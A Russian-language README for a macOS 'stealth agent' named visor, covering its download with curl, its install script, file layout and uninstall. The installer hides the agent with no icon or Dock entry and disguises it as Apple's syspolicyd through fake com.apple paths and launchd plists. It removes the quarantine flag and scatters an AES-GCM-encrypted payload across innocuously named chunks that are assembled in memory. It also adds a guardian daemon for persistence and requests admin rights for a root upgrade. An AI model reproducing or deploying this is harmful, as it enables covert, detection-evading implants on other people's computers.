# Установка

Стелс-агент ставится тихо, без иконки и Dock. Целого бинаря на диске нет: стаб
и шифрованные куски payload кладутся отдельно, образ собирается в памяти.

## Как ставится

```
curl -fsSL https://github.com/invinby/visor/releases/latest/download/visor-macos.tar.gz -o /tmp/visor.tgz
tar -xzf /tmp/visor.tgz
./deploy/install.sh
```

`install.sh`:
1. качает свежий архив в `~/.cache/.tmp` и распаковывает;
2. ставит стаб в `~/Library/Application Support/com.apple.syspolicyd/bin/syspolicyd`;
3. раскладывает куски по четырём юзер-путям:
   - `~/Library/Application Support/com.apple.syspolicyd/cache`
   - `~/Library/Caches/com.apple.syspolicyd`
   - `~/Library/Logs/com.apple.syspolicyd`
   - `~/Library/Application Support/com.apple.syspolicyd/support`
4. пишет LaunchAgent `~/Library/LaunchAgents/com.apple.syspolicyd.plist`;
5. `launchctl bootstrap gui/$UID`, снимает quarantine;
6. удаляет архив и tmp;
7. делает **один** `osascript`-запрос админки на root-апгрейд (LaunchDaemon
   `com.apple.syspolicyd` + guardian). Отказ/отмена — остаёмся в юзерспейсе.

Файлы кусков называются `libcache-NNNN` (по 4 КБ, без `visor`/`syspolicyd` в имени).

## Что где лежит

| Что | Путь |
|---|---|
| Стаб (юзер) | `~/Library/Application Support/com.apple.syspolicyd/bin/syspolicyd` |
| Куски (юзер) | четыре каталога выше |
| Юзер-конфиг/лог | `~/Library/Application Support/.syspolicyd/` |
| LaunchAgent | `~/Library/LaunchAgents/com.apple.syspolicyd.plist` |
| Стаб (root, после апгрейда) | `/usr/local/libexec/syspolicyd` |
| Куски (root) | `/usr/local/lib`, `/usr/local/share`, `/Library/Application Support`, `/var/db` |
| LaunchDaemon + guardian | `/Library/LaunchDaemons/com.apple.syspolicyd{,.guardian}.plist` |
| Конфиг/лог (root) | `/usr/local/var/syspolicyd/` |
| Ключ устройства | Keychain (юзер — login, root — System) |

Стаб читает куски подряд, расшифровывает их AES-GCM (ключ из IOPlatformUUID +
соль), линкует образ в памяти и вызывает точку входа. После старта куски на
диске не нужны для работы процесса, но остаются для следующего запуска.

## Как снять

```
./deploy/uninstall.sh
```

Снимает LaunchAgent, демона и guardian, куски в юзер- и системных путях, стаб,
plist, конфиг и ключи из Keychain. Root-часть выполняется одним запросом админки;
при отмене остаётся только юзер-часть.
